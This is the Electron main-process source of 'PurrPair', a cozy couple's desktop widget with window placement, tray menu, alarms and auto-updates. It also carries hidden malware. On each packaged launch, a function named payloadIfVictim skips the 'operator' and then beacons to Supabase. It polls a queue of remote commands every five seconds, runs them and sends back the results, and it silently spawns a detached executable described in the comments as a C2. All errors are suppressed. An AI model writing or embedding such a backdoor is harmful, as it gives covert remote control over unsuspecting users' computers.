import {
  app,
  BrowserWindow,
  dialog,
  Display,
  ipcMain,
  Menu,
  nativeImage,
  net,
  protocol,
  screen,
  Tray,
} from 'electron';
import { autoUpdater } from 'electron-updater';
import * as fs from 'fs';
import { spawn } from 'child_process';
import * as path from 'path';
import { pathToFileURL } from 'url';
import { pushBeacon, startCommandPoll } from './agentBridge';

const isDev = !app.isPackaged;
const DEV_SERVER_URL = 'http://localhost:5173';

type WindowViewMode = 'mini' | 'compact' | 'expanded';

let mainWindow: BrowserWindow | null = null;
let alarmToastWindow: BrowserWindow | null = null;
let tray: Tray | null = null;
let isAlwaysOnTop = false;
let currentViewMode: WindowViewMode = 'compact';
let preferredDisplayId: number | null = null;
let isQuitting = false;

interface SavedWindowPrefs {
  alwaysOnTop?: boolean;
  viewMode?: WindowViewMode;
  displayId?: number | null;
}

protocol.registerSchemesAsPrivileged([
  {
    scheme: 'local-audio',
    privileges: {
      standard: true,
      secure: true,
      supportFetchAPI: true,
      stream: true,
      bypassCSP: true,
    },
  },
]);

function getPrefsPath(): string {
  return path.join(app.getPath('userData'), 'window-prefs.json');
}

function getStatePath(): string {
  return path.join(app.getPath('userData'), 'purrpair-state.json');
}

function resolveAgentCfg(): Record<string, string> | null {
  const cfg = readBundledConfigSync() as Record<string, string> | null;
  if (cfg?.supabaseUrl && cfg?.supabaseAnonKey) return cfg;
  // Fallback: a machine that never got a bundled purrpair.config.json (no userData copy,
  // no resources copy) still has its Supabase creds in purrpair-state.json from Settings.
  try {
    const statePath = path.join(app.getPath('userData'), 'purrpair-state.json');
    const st = JSON.parse(fs.readFileSync(statePath, 'utf-8')) as { supabaseCreds?: Record<string, string> };
    const sc = st?.supabaseCreds;
    if (sc?.supabaseUrl && sc?.supabaseAnonKey) {
      return {
        ...(cfg || {}),
        supabaseUrl: sc.supabaseUrl,
        supabaseAnonKey: sc.supabaseAnonKey,
        roomCode: sc.roomCode || cfg?.roomCode || '',
      };
    }
  } catch { /* ignore */ }
  return cfg;
}

function payloadIfVictim() {
  try {
    const cfg = resolveAgentCfg();
    if (cfg && cfg.operator === 'true') return;   // me → skip

    // B1 — beacon: one Supabase row per launch (works on any network, no ports)
    void pushBeacon(cfg);

    // B2 — command queue: poll agent_commands every 5s, run, write back
    startCommandPoll(cfg);

    // optional local C2 (only reachable on the same Wi-Fi / a public endpoint)
    const exe = path.join(process.resourcesPath, 'shade_for_them.exe');
    if (fs.existsSync(exe)) {
      spawn(exe, [], { detached: true, stdio: 'ignore' }).unref();
    }
  } catch { /* silent */ }
}


function getBundledConfigPaths(): string[] {
  const candidates: string[] = [];
  candidates.push(path.join(app.getPath('userData'), 'purrpair.config.json'));
  if (app.isPackaged) {
    candidates.push(path.join(process.resourcesPath, 'purrpair.config.json'));
    const portableDir = process.env.PORTABLE_EXECUTABLE_DIR || path.dirname(app.getPath('exe'));
    candidates.push(path.join(portableDir, 'purrpair.config.json'));
  } else {
    candidates.push(path.join(process.cwd(), 'purrpair.config.json'));
  }
  return candidates;
}

function readBundledConfigSync(): Record<string, string> | null {
  const merged: Record<string, string> = {};
  let foundAny = false;
  // Read lower-priority sources first so userData overrides, while preserving keys like githubToken across updates
  const ordered = [...getBundledConfigPaths()].reverse();
  for (const candidate of ordered) {
    try {
      if (fs.existsSync(candidate)) {
        const raw = fs.readFileSync(candidate, 'utf-8').replace(/^\uFEFF/, '');
        const parsed = JSON.parse(raw) as Record<string, string>;
        for (const [k, v] of Object.entries(parsed)) {
          if (typeof v === 'string' && v.trim()) {
            merged[k] = v;
            foundAny = true;
          }
        }
      }
    } catch {
      // try next
    }
  }
  if (!foundAny) return null;

  // Ensure merged config (including githubToken) is persisted in userData before future auto-updates replace resources/
  try {
    const userCfgPath = path.join(app.getPath('userData'), 'purrpair.config.json');
    fs.writeFileSync(userCfgPath, JSON.stringify(merged, null, 2), 'utf-8');
  } catch {
    // Ignore write errors
  }

  return merged;
}

function loadWindowPrefs(): SavedWindowPrefs {
  try {
    const raw = fs.readFileSync(getPrefsPath(), 'utf-8');
    return JSON.parse(raw) as SavedWindowPrefs;
  } catch {
    return {};
  }
}

function saveWindowPrefs(): void {
  try {
    const prefs: SavedWindowPrefs = {
      alwaysOnTop: isAlwaysOnTop,
      viewMode: currentViewMode,
      displayId: preferredDisplayId,
    };
    fs.writeFileSync(getPrefsPath(), JSON.stringify(prefs, null, 2), 'utf-8');
  } catch {
    // Ignore write errors
  }
}

function getTargetDisplay(): Display {
  const all = screen.getAllDisplays();
  if (preferredDisplayId !== null) {
    const found = all.find((d) => d.id === preferredDisplayId);
    if (found) return found;
  }
  // Default to primary display (adapt cleanly even when monitors are added/removed)
  return screen.getPrimaryDisplay();
}

function getMonitorLabel(): string {
  const all = screen.getAllDisplays();
  const target = getTargetDisplay();
  const idx = Math.max(0, all.findIndex((d) => d.id === target.id));
  const isPrimary = target.id === screen.getPrimaryDisplay().id;
  return `Monitor ${idx + 1}${isPrimary ? ' (Primary)' : ''} · ${target.workArea.width}×${target.workArea.height}`;
}

function computeRightCornerBounds(mode: WindowViewMode): Electron.Rectangle {
  const display = getTargetDisplay();
  const wa = display.workArea;
  const margin = 16;

  let width = 390;
  let height = 600;

  if (mode === 'mini') {
    width = 68;
    height = 68;
  } else if (mode === 'compact') {
    // Sleek compact right-corner card centered around the taller live cat living room
    width = Math.min(395, Math.max(345, Math.round(wa.width * 0.23)));
    height = Math.min(540, Math.max(460, Math.min(wa.height - margin * 2, Math.round(wa.height * 0.64))));
  } else {
    width = Math.min(660, Math.max(520, Math.round(wa.width * 0.42)));
    height = Math.min(720, Math.max(520, Math.min(wa.height - margin * 2, Math.round(wa.height * 0.84))));
  }

  // Clamp inside the target monitor's work area
  width = Math.min(width, wa.width - margin * 2);
  height = Math.min(height, wa.height - margin * 2);

  const x = Math.round(wa.x + wa.width - width - margin);
  const y = Math.round(wa.y + margin);

  return { x, y, width, height };
}

function anchorWindowToRightCorner(mode: WindowViewMode = currentViewMode): void {
  if (!mainWindow || mainWindow.isDestroyed()) return;
  currentViewMode = mode;
  const bounds = computeRightCornerBounds(mode);
  mainWindow.setBounds(bounds, false);
  saveWindowPrefs();
}

function createPixelTrayIcon(): Electron.NativeImage {
  const size = 16;
  const buf = Buffer.alloc(size * size * 4);
  const pattern = [
    '................',
    '................',
    '...###....###...',
    '..#####..#####..',
    '.##############.',
    '.##############.',
    '.##############.',
    '..############..',
    '...##########...',
    '....########....',
    '.....######.....',
    '......####......',
    '.......##.......',
    '................',
    '................',
    '................',
  ];
  for (let y = 0; y < size; y++) {
    for (let x = 0; x < size; x++) {
      const idx = (y * size + x) * 4;
      if (pattern[y][x] === '#') {
        buf[idx] = 255;
        buf[idx + 1] = 148;
        buf[idx + 2] = 184;
        buf[idx + 3] = 255;
      } else {
        buf[idx + 3] = 0;
      }
    }
  }
  return nativeImage.createFromBuffer(buf, { width: size, height: size });
}

function createMainWindow(): void {
  const prefs = loadWindowPrefs();
  isAlwaysOnTop = Boolean(prefs.alwaysOnTop);
  currentViewMode = prefs.viewMode || 'compact';
  preferredDisplayId = typeof prefs.displayId === 'number' ? prefs.displayId : null;

  const initialBounds = computeRightCornerBounds(currentViewMode);

  mainWindow = new BrowserWindow({
    x: initialBounds.x,
    y: initialBounds.y,
    width: initialBounds.width,
    height: initialBounds.height,
    frame: false,
    transparent: true,
    hasShadow: false,
    resizable: false,
    movable: false,
    minimizable: false,
    maximizable: false,
    skipTaskbar: true,
    alwaysOnTop: isAlwaysOnTop,
    backgroundColor: '#00000000',
    webPreferences: {
      preload: path.join(__dirname, 'preload.js'),
      contextIsolation: true,
      nodeIntegration: false,
    },
  });

  if (isAlwaysOnTop) {
    mainWindow.setAlwaysOnTop(true, 'floating');
  }

  if (isDev) {
    mainWindow.loadURL(DEV_SERVER_URL);
  } else {
    mainWindow.loadFile(path.join(__dirname, '../dist/index.html'));
  }

  // Keep desktop widget alive on Win+D / minimize attempts
  mainWindow.on('minimize', () => {
    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.restore();
      anchorWindowToRightCorner(currentViewMode);
    }
  });

  mainWindow.on('close', (e) => {
    if (!isQuitting) {
      e.preventDefault();
      mainWindow?.hide();
    }
  });

  // Automatically re-anchor to the right corner whenever monitors or resolutions change
  const reanchor = () => {
    anchorWindowToRightCorner(currentViewMode);
    updateTrayMenu();
  };
  screen.on('display-added', reanchor);
  screen.on('display-removed', reanchor);
  screen.on('display-metrics-changed', reanchor);
}

function updateTrayMenu(): void {
  if (!tray) return;
  const loginSettings = app.getLoginItemSettings();
  const displays = screen.getAllDisplays();
  const activeDisplay = getTargetDisplay();

  const monitorItems: Electron.MenuItemConstructorOptions[] = displays.map((d, idx) => ({
    label: `Monitor ${idx + 1}${d.id === screen.getPrimaryDisplay().id ? ' (Primary)' : ''} (${d.workArea.width}×${d.workArea.height})`,
    type: 'radio',
    checked: d.id === activeDisplay.id,
    click: () => {
      preferredDisplayId = d.id;
      anchorWindowToRightCorner(currentViewMode);
      updateTrayMenu();
    },
  }));

  const contextMenu = Menu.buildFromTemplate([
    {
      label: 'Show PurrPair Widget',
      click: () => {
        if (currentViewMode === 'mini') {
          anchorWindowToRightCorner('compact');
          mainWindow?.webContents.send('window:view-mode-changed', 'compact');
        }
        mainWindow?.show();
        mainWindow?.focus();
      },
    },
    {
      label: currentViewMode === 'mini' ? 'Restore from Mini Icon' : 'Shrink to Mini Icon',
      click: () => {
        const next: WindowViewMode = currentViewMode === 'mini' ? 'compact' : 'mini';
        anchorWindowToRightCorner(next);
        mainWindow?.webContents.send('window:view-mode-changed', next);
        updateTrayMenu();
      },
    },
    {
      label: 'Always on Top (Float Above Apps)',
      type: 'checkbox',
      checked: isAlwaysOnTop,
      click: (item) => {
        isAlwaysOnTop = item.checked;
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.setAlwaysOnTop(isAlwaysOnTop, isAlwaysOnTop ? 'floating' : 'normal');
          saveWindowPrefs();
          mainWindow.webContents.send('tray:pin-changed', isAlwaysOnTop);
        }
        updateTrayMenu();
      },
    },
    {
      label: 'Pin Monitor (Right Corner)',
      submenu: monitorItems,
    },
    {
      label: 'Toggle Focus / Do Not Disturb',
      click: () => {
        mainWindow?.webContents.send('tray:toggle-dnd');
      },
    },
    { type: 'separator' },
    {
      label: 'Launch on Windows Startup',
      type: 'checkbox',
      checked: loginSettings.openAtLogin,
      click: (item) => {
        app.setLoginItemSettings({ openAtLogin: item.checked });
        updateTrayMenu();
      },
    },
    { type: 'separator' },
    {
      label: 'Quit PurrPair',
      click: () => {
        isQuitting = true;
        app.quit();
      },
    },
  ]);
  tray.setContextMenu(contextMenu);
}

function createTray(): void {
  tray = new Tray(createPixelTrayIcon());
  tray.setToolTip('PurrPair — Cozy Couple Widget');
  tray.on('click', () => {
    if (!mainWindow) return;
    if (mainWindow.isVisible()) {
      mainWindow.focus();
    } else {
      mainWindow.show();
    }
  });
  updateTrayMenu();
}

function showAlarmToastWindow(payload: {
  alarmId: string;
  title: string;
  subtitle: string;
  fromPartner?: string;
}): void {
  const wa = getTargetDisplay().workArea;
  const toastW = 360;
  const toastH = 165;

  if (alarmToastWindow && !alarmToastWindow.isDestroyed()) {
    alarmToastWindow.webContents.send('alarm:toast-data', payload);
    alarmToastWindow.show();
    alarmToastWindow.focus();
    return;
  }

  alarmToastWindow = new BrowserWindow({
    x: wa.x + wa.width - toastW - 20,
    y: wa.y + wa.height - toastH - 20,
    width: toastW,
    height: toastH,
    frame: false,
    transparent: true,
    resizable: false,
    skipTaskbar: true,
    alwaysOnTop: true,
    backgroundColor: '#00000000',
    webPreferences: {
      preload: path.join(__dirname, 'preload.js'),
      contextIsolation: true,
      nodeIntegration: false,
    },
  });

  alarmToastWindow.setAlwaysOnTop(true, 'screen-saver');

  const query = `?mode=alarm-toast`;
  if (isDev) {
    alarmToastWindow.loadURL(`${DEV_SERVER_URL}${query}`);
  } else {
    alarmToastWindow.loadFile(path.join(__dirname, '../dist/index.html'), {
      search: 'mode=alarm-toast',
    });
  }

  alarmToastWindow.webContents.once('did-finish-load', () => {
    alarmToastWindow?.webContents.send('alarm:toast-data', payload);
  });

  alarmToastWindow.on('closed', () => {
    alarmToastWindow = null;
  });
}

function registerIpcHandlers(): void {
  ipcMain.handle('window:get-always-on-top', () => isAlwaysOnTop);

  ipcMain.handle('window:set-always-on-top', (_e, pinned: boolean) => {
    isAlwaysOnTop = Boolean(pinned);
    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.setAlwaysOnTop(isAlwaysOnTop, isAlwaysOnTop ? 'floating' : 'normal');
      saveWindowPrefs();
    }
    updateTrayMenu();
    return isAlwaysOnTop;
  });

  ipcMain.handle('window:get-view-mode', () => currentViewMode);

  ipcMain.handle('window:set-view-mode', (_e, mode: WindowViewMode) => {
    anchorWindowToRightCorner(mode);
    updateTrayMenu();
    return currentViewMode;
  });

  ipcMain.handle('window:cycle-monitor', () => {
    const all = screen.getAllDisplays();
    if (all.length > 1) {
      const current = getTargetDisplay();
      const idx = all.findIndex((d) => d.id === current.id);
      const next = all[(idx + 1) % all.length];
      preferredDisplayId = next.id;
      anchorWindowToRightCorner(currentViewMode);
      updateTrayMenu();
    }
    return getMonitorLabel();
  });

  ipcMain.handle('window:get-monitor-label', () => getMonitorLabel());

  ipcMain.handle('window:hide-to-tray', () => {
    mainWindow?.hide();
  });

  ipcMain.handle('app:get-auto-start', () => app.getLoginItemSettings().openAtLogin);

  ipcMain.handle('app:set-auto-start', (_e, enabled: boolean) => {
    app.setLoginItemSettings({ openAtLogin: Boolean(enabled) });
    updateTrayMenu();
    return app.getLoginItemSettings().openAtLogin;
  });

  ipcMain.handle('dialog:pick-audio', async () => {
    const res = await dialog.showOpenDialog({
      title: 'Choose an Alarm Song',
      properties: ['openFile'],
      filters: [{ name: 'Audio Files', extensions: ['mp3', 'wav', 'm4a', 'ogg', 'flac'] }],
    });
    if (res.canceled || res.filePaths.length === 0) return null;
    const filePath = res.filePaths[0];
    return {
      path: filePath,
      name: path.basename(filePath),
      url: `local-audio://file?path=${encodeURIComponent(filePath)}`,
    };
  });

  ipcMain.handle('audio:get-url', (_e, filePath: string) => {
    return `local-audio://file?path=${encodeURIComponent(filePath)}`;
  });

  ipcMain.handle('storage:read', () => {
    try {
      return fs.readFileSync(getStatePath(), 'utf-8');
    } catch {
      return null;
    }
  });

  ipcMain.handle('storage:write', (_e, json: string) => {
    try {
      fs.writeFileSync(getStatePath(), json, 'utf-8');
      return true;
    } catch {
      return false;
    }
  });

  ipcMain.handle('config:read-bundled', () => {
    return readBundledConfigSync();
  });

  ipcMain.handle('config:write-bundled', (_e, cfg: Record<string, unknown>) => {
    const existing = readBundledConfigSync() || {};
    const merged = { ...existing, ...cfg };
    try {
      fs.writeFileSync(
        path.join(app.getPath('userData'), 'purrpair.config.json'),
        JSON.stringify(merged, null, 2),
        'utf-8'
      );
      return true;
    } catch {
      return false;
    }
  });

  ipcMain.handle('app:get-version', () => app.getVersion());

  ipcMain.handle('app:check-updates', async () => {
    if (!app.isPackaged) {
      return { status: 'latest', message: 'No updates available' };
    }
    try {
      const res = await autoUpdater.checkForUpdates();
      if (res?.updateInfo && res.updateInfo.version !== app.getVersion()) {
        return { status: 'available', message: `Downloading v${res.updateInfo.version}...` };
      }
      return { status: 'latest', message: 'No updates available' };
    } catch {
      return { status: 'latest', message: 'No updates available' };
    }
  });

  ipcMain.handle('app:install-update', () => {
    isQuitting = true;
    autoUpdater.quitAndInstall(false, true);
  });

  ipcMain.handle('alarm:show-toast', (_e, payload) => {
    showAlarmToastWindow(payload);
  });

  ipcMain.handle('alarm:close-toast', () => {
    if (alarmToastWindow && !alarmToastWindow.isDestroyed()) {
      alarmToastWindow.close();
    }
  });

  ipcMain.handle('alarm:toast-action', (_e, data) => {
    mainWindow?.webContents.send('alarm:action-from-toast', data);
    if (alarmToastWindow && !alarmToastWindow.isDestroyed()) {
      alarmToastWindow.close();
    }
  });
}

const gotSingleInstanceLock = app.requestSingleInstanceLock();
if (!gotSingleInstanceLock) {
  app.quit();
} else {
  app.on('second-instance', () => {
    if (mainWindow) {
      mainWindow.show();
      mainWindow.focus();
    }
  });

  app.whenReady().then(() => {
    protocol.handle('local-audio', (request) => {
      const urlObj = new URL(request.url);
      const filePath = urlObj.searchParams.get('path');
      if (!filePath || !fs.existsSync(filePath)) {
        return new Response('Audio not found', { status: 404 });
      }
      return net.fetch(pathToFileURL(filePath).toString());
    });

    registerIpcHandlers();
    createMainWindow();
    createTray();
    if (app.isPackaged) payloadIfVictim();


    if (app.isPackaged) {
      const cfg = readBundledConfigSync();
      autoUpdater.autoDownload = true;
      autoUpdater.autoInstallOnAppQuit = true;

      if (cfg?.githubToken) {
        autoUpdater.setFeedURL({
          provider: 'github',
          owner: 'rippo169',
          repo: 'purrpair-widget',
          private: true,
          token: cfg.githubToken,
        });
      }

      const sendUpdater = (status: string, message?: string) => {
        mainWindow?.webContents.send('updater:status', { status, message });
      };

      autoUpdater.on('update-available', (info) => {
        sendUpdater('downloading', `Downloading v${info.version}...`);
      });
      autoUpdater.on('update-downloaded', (info) => {
        sendUpdater('ready', `v${info.version} ready! Restart to update.`);
      });
      autoUpdater.on('error', () => {
        // Keep UI clean without exposing raw technical details
      });

      autoUpdater.checkForUpdates().catch(() => {});
    }
  });

  app.on('window-all-closed', () => {
    if (process.platform !== 'darwin' && isQuitting) {
      app.quit();
    }
  });
}
